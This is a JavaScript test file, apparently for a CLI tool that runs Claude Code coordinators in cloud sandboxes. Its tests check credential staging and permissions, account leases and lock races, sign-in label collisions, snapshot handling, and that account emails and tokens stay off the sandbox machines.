  const existing = JSON.stringify({ claudeAiOauth: { accessToken: 'old', refreshToken: 'old', expiresAt: 1, scopes: [] }, mcpOAuth: { github: { accessToken: 'mcp-tok' } } });
  const f = fixture({ cred: existing });
  seedAccount(f, 'work', { cred: CRED(9e12), email: 'a@x' });
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--account', 'work'], f.deps);
  assert.ok(!f.log.writes.some((w) => /\.claude\/\.credentials\.json$/.test(w.p)), 'nothing is written at the credentials path directly');
  const staged = f.log.writes.find((w) => /credentials\.new$/.test(w.p));
  assert.ok(staged, 'the credential was staged inside the config dir');
  assert.match(staged.p, /^\/data\/home\/\.config\/cloudy-cloud\//, 'the staged file sits under the mode-700 config dir');
  const body = JSON.parse(staged.d);
  assert.equal(body.mcpOAuth?.github?.accessToken, 'mcp-tok', 'the machine\'s other credential keys were kept');
  assert.equal(body.claudeAiOauth?.refreshToken, TOK, 'the saved sign-in was merged in');
  assert.ok(f.log.cmds.some((c) => /chmod 700/.test(c) && /credentials\.new/.test(c)), 'the staged file was created empty inside a mode-700 dir');
  assert.ok(f.log.cmds.some((c) => /mv -f .*credentials\.new.*\.credentials\.json/.test(c)), 'the staged file was moved into place');
  assertNoToken(f);
});

// P1-1: an expired reservation must still be THIS run's reservation — a lease bound (or re-reserved)
// while the listing was in flight is never released under it.
test('a reservation bound while a listing is in flight is not expired under it', async () => {
  const f = fixture();
  seedAccount(f, 'work', { cred: CRED(9e12), leasedBy: { name: 'boss', pending: true, resId: 'r1' }, leasedAt: 1 });
  const list0 = f.deps.sdk.Sandbox.list;
  f.deps.sdk.Sandbox.list = async (o) => {
    // The start that made the reservation binds it to the new machine while the listing is in flight.
    accounts.bindLease(accDir(f), 'work', { name: 'boss', machineId: 'm1', provider: 'instabox', pending: true }, Date.now());
    return list0(o);
  };
  await main(['accounts', 'ls'], f.deps);
  assert.equal(accounts.readIndex(accDir(f)).work?.leasedBy?.machineId, 'm1', 'the just-bound lease was released by the stale sweep');
});

test('an expired reservation releases only itself — a newer reservation of the label survives', async () => {
  const f = fixture();
  seedAccount(f, 'work', { cred: CRED(9e12), leasedBy: { name: 'boss', pending: true, resId: 'r1' }, leasedAt: 1 });
  const list0 = f.deps.sdk.Sandbox.list;
  f.deps.sdk.Sandbox.list = async (o) => {
    // The stale reservation was released and start reserved again while the listing was in flight.
    accounts.release(accDir(f), 'work');
    accounts.lease(accDir(f), 'work', { name: 'boss', pending: true, resId: 'r2' }, Date.now());
    return list0(o);
  };
  await main(['accounts', 'ls'], f.deps);
  assert.equal(accounts.readIndex(accDir(f)).work?.leasedBy?.resId, 'r2', 'the replacement reservation was expired under the old listing');
});

// P2-4: a create that never produces a machine frees the reservation so a retry can start at once.
test('a create refusal releases the account reservation this start made', async () => {
  const f = fixture();
  seedAccount(f, 'work', { email: 'a@x' });
  f.deps.sdk.Sandbox.create = async () => { throw Object.assign(new Error('quota'), { code: 'quota_exceeded' }); };
  await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--account', 'work'], f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.equal(accounts.readIndex(accDir(f)).work?.leasedBy, undefined, 'the refused create freed the reservation');
});

// P1-2: a credential file with no index row has no verified owner — it lists as needing attention
// and is never delivered to a machine.
test('a credential file with no index row is listed as needing attention and is never picked', async () => {
  const f = fixture({ auth: [NOT_YET] });
  accounts.saveCredential(accDir(f), 'work', CRED(9e12)); // a file dropped without its index row
  await main(['accounts', 'ls'], f.deps);
  assert.match(f.log.out.at(-1), /work.*needs sign-in/);
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  assert.equal(f.log.create[0].opts.metadata.account, undefined, 'a file without an index row was not delivered');
  assert.ok(!f.log.writes.some((w) => /credentials\.new|\.credentials\.json/.test(w.p)), 'no credential was delivered');
});

// P1-3: the credential read and the index write are separated by time; under the lock the entry
// must still exist, still hold the lease we synced for, and still be the same Claude identity.
test('syncBack re-verifies under the lock: the lease it expected and the same Claude identity — a removed account is not recreated', async () => {
  const dir = join(mkdtempSync(join(tmpdir(), 'cc-acc-')), 'accounts');
  const mkSbx = (email) => ({
    files: { read: async () => CRED(9e12 + 9) },
    commands: { run: async (c) => (/auth status/.test(c) ? { stdout: JSON.stringify({ loggedIn: true, authMethod: 'claude.ai', email }) } : /CLAUDE_CONFIG_DIR/.test(c) ? { stdout: '/h/.claude' } : { stdout: '' }) },
  });
  // An account removed while the read was in flight is never recreated.
  assert.equal(await accounts.syncBack(dir, mkSbx('a@x'), 'gone', 1, { machineId: 'm1', provider: 'instabox' }), 'moved');
  assert.equal(accounts.readIndex(dir).gone, undefined, 'no index row was recreated');
  assert.equal(existsSync(accounts.credFile(dir, 'gone')), false, 'no credential file was recreated');
  accounts.updateAccount(dir, 'work', (e) => ({ ...e, email: 'a@x', leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } }));
  // A different Claude identity on the machine is not written under this label.
  assert.equal(await accounts.syncBack(dir, mkSbx('b@x'), 'work', 1, { machineId: 'm1', provider: 'instabox' }), 'moved');
  assert.equal(existsSync(accounts.credFile(dir, 'work')), false);
  // A lease that moved to another machine refuses the write.
  assert.equal(await accounts.syncBack(dir, mkSbx('a@x'), 'work', 1, { machineId: 'm_old', provider: 'instabox' }), 'moved');
  assert.equal(existsSync(accounts.credFile(dir, 'work')), false);
  // The same lease and identity still syncs.
  assert.equal(await accounts.syncBack(dir, mkSbx('a@x'), 'work', 1, { machineId: 'm1', provider: 'instabox' }), 'synced');
  assert.equal(readFileSync(accounts.credFile(dir, 'work'), 'utf8'), CRED(9e12 + 9));
});

// P1-5: the lock never reclaims a live holder by age alone, and release removes only the claim the
// holder itself wrote.
test('a live process keeps the accounts lock — its claim is never reclaimed by age or a dead-owner check', () => {
  const dir = mkdtempSync(join(tmpdir(), 'cc-lock-'));
  const kid = spawn(process.execPath, ['-e', 'setInterval(()=>{},1000)'], { stdio: 'ignore' });
  try {
    // A live holder's claim names a live pid with its start token: however old it looks, it is never
    // reclaimed — and never removed.
    mkdirSync(join(dir, 'index.lock.d'), { recursive: true });
    const claim = join(dir, 'index.lock.d', `claim-${kid.pid}-00000000-0000-4000-8000-000000000000`);
    writeFileSync(claim, `${kid.pid} 00000000-0000-4000-8000-000000000000 1 0 ${accounts.watcherToken(kid.pid)}`, { mode: 0o600 });
    const past = new Date(Date.now() - 10 * 60_000);
    utimesSync(claim, past, past); // far older than the former 120 s stale window
    const t0 = Date.now();
    assert.throws(() => accounts.withLock(dir, () => {}), /Timed out waiting for the accounts lock/);
    assert.ok(Date.now() - t0 > 10_000, 'a live holder was never reclaimed');
    assert.ok(existsSync(claim), 'the live holder\'s claim was never removed');
  } finally { kid.kill('SIGKILL'); }
});

test('releasing the accounts lock removes only the holder\'s own claim — another owner\'s files stay', () => {
  const dir = mkdtempSync(join(tmpdir(), 'cc-lock-rel-'));
  const foreign = join(dir, 'index.lock.d', 'claim-999999-00000000-0000-4000-8000-000000000000');
  accounts.withLock(dir, () => {
    // A foreign claim appearing mid-section is not the holder's to remove: release touches only our own.
    writeFileSync(foreign, '999999 00000000-0000-4000-8000-000000000000 9 0 whatever', { mode: 0o600 });
  });
  assert.equal(readFileSync(foreign, 'utf8'), '999999 00000000-0000-4000-8000-000000000000 9 0 whatever', 'another owner\'s claim was not removed');
});

// P1-6: a machine that vanished only from the label-filtered listing still exists — the lease is
// released only after an unfiltered id lookup in its provider also fails to find it.
test('a lease whose machine vanished only from the role-filtered listing is kept', async () => {
  const f = fixture({ cred: CRED(9e12) });
  // The machine is still there but lost its purpose/role labels — the coordinator listing cannot see it.
  f.machines.push({ sandboxId: 'm1', name: 'coord-boss', state: 'running', startedAt: new Date(), metadata: { name: 'boss', install: f.iid } });
  seedAccount(f, 'work', { leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  await main(['accounts', 'ls'], f.deps);
  const idx = accounts.readIndex(accDir(f));
  assert.equal(idx.work.leasedBy?.machineId, 'm1', 'a label change alone must not free the account');
  assert.equal(idx.work.needsSignIn, undefined);
  const g = fixture({ cred: CRED(9e12) });
  g.machines.push({ sandboxId: 'm1', name: 'coord-boss', state: 'running', startedAt: new Date(), metadata: { name: 'boss', install: g.iid } });
  seedAccount(g, 'work', { leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  await main(['accounts', 'sync'], g.deps);
  assert.equal(accounts.readIndex(accDir(g)).work.leasedBy?.machineId, 'm1');
});

// An explicit --account never overrides a needsSignIn mark: the saved credential may be dead.
test('start --account refuses an account marked needsSignIn', async () => {
  const f = fixture();
  seedAccount(f, 'stale', { email: 'a@x', needsSignIn: true });
  const e = await main(['start', 'boss', '--repo', 'https://github.com/o/r', '--account', 'stale'], f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /needs a fresh sign-in|needs sign-in/i);
  assert.equal(f.log.create.length, 0, 'no machine was created');
});

// P2: `accounts rm` temp-file cleanup matches the exact `<label>.json.tmp-<pid>` format only — a
// sibling label that shares the prefix must survive.
test('accounts rm deletes only this label\'s exact temp files — a sibling label\'s file survives', async () => {
  const f = fixture();
  seedAccount(f, 'work', { email: 'a@x' });
  accounts.saveCredential(accDir(f), 'work.json.tmp-team', CRED(9e12)); // shares the tmp- prefix
  await main(['accounts', 'rm', 'work'], f.deps);
  assert.equal(existsSync(accounts.credFile(accDir(f), 'work.json.tmp-team')), true, 'another label\'s file was not swept up');
  assert.equal(existsSync(accounts.credFile(accDir(f), 'work')), false);
});

// P2: a finished sign-in colliding with a DIFFERENT identity's label falls back to a fresh label —
// that account's saved credential is never overwritten. An explicit --account naming it refuses.
test('a sign-in colliding with another identity\'s label falls back to a fresh label; an explicit --account naming it refuses', async () => {
  const SIGNED_B = JSON.stringify({ loggedIn: true, authMethod: 'claude.ai', storedClaudeAiLogin: true, email: 'dev+ops@example.com' });
  // emailLabel('dev+ops@example.com') === 'dev-ops@example.com' — already another account's label.
  const f = fixture({ pane: 'Enter the code from your browser', cred: CRED(9e12), auth: [SIGNED_B, SIGNED_B] });
  ownMachine(f, 'boss');
  seedAccount(f, 'dev-ops@example.com', { cred: CRED(1), email: 'dev-ops@example.com' });
  await main(['login', 'boss', '--code', 'X'], f.deps);
  const idx = accounts.readIndex(accDir(f));
  assert.equal(readFileSync(accounts.credFile(accDir(f), 'dev-ops@example.com'), 'utf8'), CRED(1), 'the other identity\'s credential was not overwritten');
  const fresh = Object.keys(idx).find((l) => l !== 'dev-ops@example.com');
  assert.ok(fresh, 'the sign-in was saved under a fresh label');
  assert.equal(idx[fresh].email, 'dev+ops@example.com');
  assert.equal(idx[fresh].leasedBy?.machineId, 'm1');
  const g = fixture({ pane: 'Enter the code from your browser', cred: CRED(9e12), auth: [SIGNED_B, SIGNED_B] });
  ownMachine(g, 'boss');
  seedAccount(g, 'work', { cred: CRED(1), email: 'someone@example.com' });
  const e = await main(['login', 'boss', '--code', 'X', '--account', 'work'], g.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /different|another/i);
  assert.equal(readFileSync(accounts.credFile(accDir(g), 'work'), 'utf8'), CRED(1), 'the saved credential survived');
});

// P2: `claude auth status` exit 1 is the CLI's definite signed-out answer — it parses from the
// error's stdout; only a transport failure (no exit code) is inconclusive.
test('a claude auth status exit 1 carrying signed-out JSON still reads as signed out', async () => {
  const sbx = { commands: { run: async (c) => { if (/auth status/.test(c)) throw Object.assign(new Error('exit 1'), { exitCode: 1, stdout: NOT_YET, stderr: '' }); return { stdout: '' }; } } };
  const j = await accounts.authStatus(sbx);
  assert.equal(j?.loggedIn, false, 'a definite signed-out status on exit 1 is not inconclusive');
  const dead = { commands: { run: async () => { throw new Error('connection reset'); } } };
  assert.equal(await accounts.authStatus(dead), null, 'a transport failure stays inconclusive');
});

// P2: the watcher file's lstart token and the live token must compare in the same normalized form —
// macOS ps pads single-digit days with a second space.
test('the watcher lstart token compares the same normalized form it was stored with', () => {
  const dir = mkdtempSync(join(tmpdir(), 'cc-watch-norm-'));
  const bin = mkdtempSync(join(tmpdir(), 'cc-ps-'));
  const raw = 'Thu Nov  5 10:00:00 2026'; // what ps really prints on a single-digit day
  writeFileSync(join(bin, 'ps'), `#!/bin/sh\necho '${raw}'\n`, { mode: 0o755 });
  const path0 = process.env.PATH;
  process.env.PATH = `${bin}:${path0}`;
  try {
    writeFileSync(join(dir, accounts.WATCH_PID), `${process.pid} ${raw}`);
    assert.equal(accounts.watcherAlive(dir), true, 'the stored and live tokens must compare whitespace-normalized');
    writeFileSync(join(dir, accounts.WATCH_PID), `${process.pid} foreign-token`);
    accounts.releaseWatcher(dir);
    assert.ok(existsSync(join(dir, accounts.WATCH_PID)), 'a foreign token\'s file is not released');
  } finally { process.env.PATH = path0; }
});

// P2-8: SNAPSHOT_CLEAN must equal the saved snapshot id — a marker naming another snapshot proves
// nothing about this one.
test('SNAPSHOT_CLEAN must equal the saved snapshot id — a marker naming another snapshot is not trusted', async () => {
  const f = fixture({ snapshot: 'sn_old' });
  f.deps.env.CLOUDY_CLOUD_SNAPSHOT_CLEAN = 'sn_other'; // proves only that SOME image was clean, not this one
  const notes = [];
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], { ...f.deps, note: (s) => notes.push(s) });
  assert.equal(f.log.create[0].template, 'agent-browser', 'a clean marker for another snapshot is not trusted');
});

// P2-8: --forget drops the pending record too, and a save finishing after a forget does not write
// the snapshot back.
test('image --forget also drops the pending record', async () => {
  const f = fixture({ snapshot: '' });
  writeFileSync(f.configFile, 'KEEP=1\nCLOUDY_CLOUD_PENDING_SNAPSHOT=m_img:sn_p\nCLOUDY_CLOUD_PENDING_CLEAN=sn_p\n', { mode: 0o600 });
  await main(['image', '--forget'], f.deps);
  assert.equal(readFileSync(f.configFile, 'utf8').trim(), 'KEEP=1', 'the pending record was forgotten too');
});

test('a save that finishes after image --forget does not write the snapshot back', async () => {
  const f = fixture({ snapshot: '', snapStatus: () => 'pending' });
  let forgot = false;
  f.deps.sdk.Sandbox.getSnapshot = async (id, o) => {
    if (!forgot) { forgot = true; writeFileSync(f.configFile, '', { mode: 0o600 }); } // the concurrent forget
    return { id, status: 'ready' };
  };
  await main(['image'], f.deps);
  const cfg = readFileSync(f.configFile, 'utf8');
  assert.doesNotMatch(cfg, /CLOUDY_CLOUD_COORDINATOR_SNAPSHOT|CLOUDY_CLOUD_SNAPSHOT_CLEAN|CLOUDY_CLOUD_PENDING/, 'the finished snapshot was not written back after a forget');
});

// P2: the first-run script must handle a CLAUDE_CONFIG_DIR that differs from HOME and may not
// exist yet — both .claude.json and settings.json land there.
test('the first-run script works with a CLAUDE_CONFIG_DIR that differs from HOME and may not exist', () => {
  const home = mkdtempSync(join(tmpdir(), 'cc-home-'));
  const cc = join(home, 'claude-conf'); // deliberately missing
  const r = spawnSync(process.execPath, ['-e', FIRST_RUN_SCRIPT], { env: { HOME: home, CLAUDE_CONFIG_DIR: cc, PATH: '/usr/bin:/bin' }, encoding: 'utf8' });
  assert.equal(r.status, 0, r.stderr);
  assert.equal(JSON.parse(readFileSync(join(cc, '.claude.json'), 'utf8')).hasCompletedOnboarding, true);
  assert.equal(JSON.parse(readFileSync(join(cc, 'settings.json'), 'utf8')).skipDangerousModePermissionPrompt, true);
  assert.ok(!existsSync(join(home, '.claude', 'settings.json')), 'settings went to CLAUDE_CONFIG_DIR, not ~/.claude');
});

// P2: `cloud --account X` reattaching to a coordinator that runs another account silently ignores
// the flag — refuse instead.
test('cloud --account refuses to reattach to a coordinator that uses a different account', async () => {
  const f = fixture();
  f.machines.push({ sandboxId: 'm1', name: 'coord-boss', state: 'running', startedAt: new Date(), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'boss', install: f.iid, repo: 'owner/cloudrepo', branch: 'main', account: 'work' } });
  const e = await main(['cloud', '--name', 'boss', '--account', 'other', '--json'], { ...f.deps, cwd: ghRepo() }).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /does not use account|runs on account work/i);
  assert.ok(!/Reattaching to|reattached.: ?true/i.test(f.log.out.join('\n')), 'no reattach happened');
});

// ---- Devin Review (PR #216) ----

// #216-1 (red): a replacement sign-in on a leased coordinator is saved UNDER THE SAME LEASE — the
// lease moves to the sign-in's label and the old label is unbound in the same locked step, so a
// second start can never pick the new sign-in while it is live on that machine.
test('a replacement sign-in on a leased coordinator is saved under the existing lease', async () => {
  const SIGNED = JSON.stringify({ loggedIn: true, authMethod: 'claude.ai', storedClaudeAiLogin: true, email: 'me@example.com' });
  const f = fixture({ pane: 'Enter the code from your browser', cred: CRED(9e12), auth: [SIGNED, SIGNED] });
  ownMachine(f, 'boss');
  seedAccount(f, 'work', { email: 'w@x', needsSignIn: true, leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  await main(['login', 'boss', '--code', 'X'], f.deps);
  const dir = accDir(f);
  const idx = accounts.readIndex(dir);
  const label = Object.keys(idx).find((l) => l !== 'work');
  assert.ok(label, 'the different sign-in was saved under its own label');
  assert.equal(idx[label].email, 'me@example.com');
  assert.deepEqual(idx[label].leasedBy, { name: 'boss', machineId: 'm1', provider: 'instabox' }, 'the machine\'s lease moved to the sign-in\'s label');
  assert.equal(idx.work.leasedBy, undefined, 'the old label was unbound in the same step');
  assert.equal(idx.work.email, 'w@x', 'the old account stayed saved');
  assert.ok(!accounts.freeAccounts(dir, Date.now()).some((a) => a.label === label), 'a second start cannot pick the live sign-in');
  assertNoToken(f);
});

// #216-2 (red): a coordinator that finishes normally releases its account cleanly — a credential
// verified current or synced while the machine lived is never marked needsSignIn on release; only
// an unverified one is (the stale-sign-in safeguard).
test('a gone coordinator releases a verified account cleanly; only an unverified one is marked needsSignIn', async () => {
  const f = fixture({ cred: CRED(9e12 + 1) });
  ownMachine(f, 'boss', { account: 'work' });
  f.machines.push({ sandboxId: 'm2', name: 'coord-two', state: 'running', startedAt: new Date('2026-01-02T03:04:05Z'), metadata: { purpose: 'cloudy-cloud', role: 'coordinator', name: 'two', install: f.iid } });
  seedAccount(f, 'work', { email: 'a@x', leasedBy: { name: 'boss', machineId: 'm1', provider: 'instabox' } });
  seedAccount(f, 'fresh', { leasedBy: { name: 'two', machineId: 'm2', provider: 'instabox' } });
  seedAccount(f, 'uncertain', { leasedBy: { name: 'ghost', machineId: 'm_gone', provider: 'instabox' } });
  // The live machines sync — their saved credentials verify; the already-gone unverified one is marked.
  await main(['accounts', 'sync'], f.deps);
  let idx = accounts.readIndex(accDir(f));
  assert.ok(idx.work.verifiedAt > 0, 'a synced credential records its verification');
  assert.ok(idx.fresh.verifiedAt > 0);
  assert.equal(idx.uncertain.needsSignIn, true, 'a credential that was never verified stays marked');
  assert.equal(idx.uncertain.leasedBy, undefined);
  // Both coordinators finish — the machines vanish from the next complete listing.
  f.machines.length = 0;
  await main(['accounts', 'sync'], f.deps);
  idx = accounts.readIndex(accDir(f));
  assert.equal(idx.work.leasedBy, undefined, 'the finished coordinator released its lease');
  assert.equal(idx.work.needsSignIn, undefined, 'a verified credential releases cleanly — no needsSignIn');
  assert.equal(idx.fresh.needsSignIn, undefined);
  assertNoToken(f);
});

// #216-3 (red): stale-lock cleanup must never remove a live holder's lock — only files whose
// recorded owner is provably dead are ever unlinked, and a live holder's claim is never such a file.
test('stale-lock cleanup can never remove a live holder\'s lock', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'cc-lock-race-'));
  const lib = `file://${resolve('src/accounts.mjs')}`;
  const alive = (pid) => { try { process.kill(pid, 0); return true; } catch (e) { return e?.code === 'EPERM'; } };
  const until = async (cond, ms = 10_000) => { const t0 = Date.now(); while (!cond()) { if (Date.now() - t0 > ms) throw new Error('timed out'); await new Promise((r) => setTimeout(r, 20)); } };
  // A holder writes a marker inside its critical section, then spins — the lock stays held.
  const hold = (marker, ms) => spawn(process.execPath, ['-e',
    `import(${JSON.stringify(lib)}).then((a) => a.withLock(${JSON.stringify(dir)}, () => { require('node:fs').writeFileSync(${JSON.stringify(marker)}, '1'); const t = Date.now(); while (Date.now() - t < ${ms}) {} }))`], { stdio: 'ignore' });
  // The lock artifacts that exist right now — whatever the protocol's on-disk shape.
  const lockFiles = () => {
    const files = [];
    if (existsSync(join(dir, 'index.lock'))) files.push(join(dir, 'index.lock'));
    const d = join(dir, 'index.lock.d');
    if (existsSync(d)) for (const f of readdirSync(d)) if (!f.endsWith('.tmp')) files.push(join(d, f));
    return files;
  };
  const liveArtifacts = () => lockFiles().filter((p) => { try { const pid = Number(readFileSync(p, 'utf8').trim().split(/\s+/)[0]); return pid > 0 && alive(pid); } catch { return false; } });
  // A holder killed mid-section leaves dead-owner artifacts behind — what a reclaimer inspects.
  const deadMark = join(dir, 'dead-inside');
  const dead = hold(deadMark, 60_000);
  await until(() => existsSync(deadMark));
  const deadExit = new Promise((r) => dead.on('exit', r));
  dead.kill('SIGKILL');
  await deadExit;
  const stale = lockFiles();
  assert.ok(stale.length, 'the killed holder left lock artifacts');
  // A live holder takes the lock — reclaiming the dead owner's artifacts if the protocol does that.
  const aMark = join(dir, 'a-inside');
  const a = hold(aMark, 3_000);
  await until(() => existsSync(aMark));
  // Replay the second reclaimer's step: it inspected the dead owner's files while stale and unlinks
  // them by pathname. Under a vulnerable protocol those paths now name the live holder's lock.
  for (const p of stale) try { unlinkSync(p); } catch { /* already gone */ }
  assert.ok(liveArtifacts().length, 'the live holder\'s lock survived the reclaim step');
  // A real second contender still cannot enter while the holder is inside.
  const bMark = join(dir, 'b-inside');
  const b = hold(bMark, 60_000);
  await new Promise((r) => setTimeout(r, 800));
  assert.equal(existsSync(bMark), false, 'a second process did not enter the held lock');
  b.kill('SIGKILL');
  if (a.exitCode == null && a.signalCode == null) await new Promise((r) => a.on('exit', r));
});

// #216-4 (yellow): a usage limit after a successful sign-in keeps the sign-in — it is saved and
// leased first, and the limit is recorded on the saved account instead of discarding it.
test('a usage limit after sign-in keeps the sign-in saved and marks the account limited', async () => {
  const SIGNED = JSON.stringify({ loggedIn: true, authMethod: 'claude.ai', storedClaudeAiLogin: true, email: 'me@example.com' });
  // login --code: the sign-in lands, then the pane reports the exhausted account.
  const f = fixture({ pane: 'Enter the code from your browser', cred: CRED(9e12), auth: [SIGNED, SIGNED] });
  ownMachine(f, 'boss');
  const connect = f.deps.sdk.Sandbox.connect;
  f.deps.sdk.Sandbox.connect = async (id) => {
    const sbx = await connect(id); const run = sbx.commands.run; let n = 0;
    sbx.commands.run = async (cmd, ...r) => (/capture-pane/.test(cmd) && n++ >= 1 ? { stdout: "You've hit your usage limit", stderr: '', exitCode: 0 } : run(cmd, ...r));
    return sbx;
  };
  const t0 = Date.now();
  const e = await main(['login', 'boss', '--code', 'X'], f.deps).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e.message, /not working after sign-in/);
  const idx = accounts.readIndex(accDir(f));
  assert.ok(idx['me@example.com'], 'the successful sign-in was still saved');
  assert.ok(idx['me@example.com'].limitedUntil > t0, 'the usage limit was recorded on the saved account');
  assert.equal(idx['me@example.com'].leasedBy?.machineId, 'm1', 'the saved sign-in is leased to this coordinator');
  assert.equal(readFileSync(accounts.credFile(accDir(f), 'me@example.com'), 'utf8'), CRED(9e12));
  assertNoToken(f);
  // Interactive login (attach + postAttach) orders the save before the health check the same way.
  const g = fixture({ cred: CRED(9e12), auth: [SIGNED, SIGNED, SIGNED] });
  ownMachine(g, 'boss');
  const connect2 = g.deps.sdk.Sandbox.connect;
  g.deps.sdk.Sandbox.connect = async (id) => {
    const sbx = await connect2(id); const run = sbx.commands.run;
    sbx.commands.run = async (cmd, ...r) => (/capture-pane/.test(cmd) ? { stdout: "You've hit your usage limit", stderr: '', exitCode: 0 } : run(cmd, ...r));
    return sbx;
  };
  const e2 = await main(['login', 'boss'], { ...g.deps, tty: true, spawn: () => ({ status: 0 }) }).then(() => { throw new Error('no fail'); }, (x) => x);
  assert.match(e2.message, /not working after sign-in/);
  const idx2 = accounts.readIndex(accDir(g));
  assert.ok(idx2['me@example.com']?.limitedUntil > t0, 'interactive login: the sign-in was saved and marked limited');
  assert.equal(idx2['me@example.com'].leasedBy?.machineId, 'm1');
  assertNoToken(g);
});

// #216-5 (yellow): a direct `coordinator attach` runs the shared post-attach account logic — a
// sign-in finished in the pane is saved and leased to that machine, exactly like `login`.
test('a direct attach saves a sign-in finished in the pane under a lease to that coordinator', async () => {
  const SIGNED = JSON.stringify({ loggedIn: true, authMethod: 'claude.ai', storedClaudeAiLogin: true, email: 'me@example.com' });
  const f = fixture({ pane: 'working', cred: CRED(9e12), auth: [SIGNED, SIGNED] });
  ownMachine(f, 'boss');
  const code = await main(['attach', 'boss'], { ...f.deps, tty: true, spawn: () => ({ status: 0 }) });
  assert.equal(code, 0, 'the attach exit status passes through');
  const idx = accounts.readIndex(accDir(f));
  assert.equal(idx['me@example.com']?.leasedBy?.name, 'boss', 'the sign-in was saved and leased to the coordinator');
  assert.equal(idx['me@example.com']?.leasedBy?.machineId, 'm1');
  assert.match(f.log.out.join('\n'), /Saved this sign-in as account me@example\.com/);
  assertNoToken(f);
});

// #216-6 (yellow): the account a coordinator uses lives in the local index lease — never in machine
// metadata, where other workspace members could read an email-derived label.
test('start never publishes the account label in machine metadata', async () => {
  const f = fixture({ cred: CRED(9e12) });
  seedAccount(f, 'me@example.com', { email: 'me@example.com' });
  await main(['start', 'boss', '--repo', 'https://github.com/o/r'], f.deps);
  const meta = f.log.create[0].opts.metadata;
  assert.equal(meta.account, undefined, 'no account label rides the machine');
  assert.ok(!JSON.stringify(meta).includes('me@example.com'), 'no email-derived value reaches machine metadata');
  assert.equal(accounts.readIndex(accDir(f))['me@example.com'].leasedBy?.name, 'boss', 'the lease is recorded locally');
  assert.ok(f.log.writes.some((w) => /credentials\.new$/.test(w.p) && w.d === CRED(9e12)), 'the credential still delivered');
});
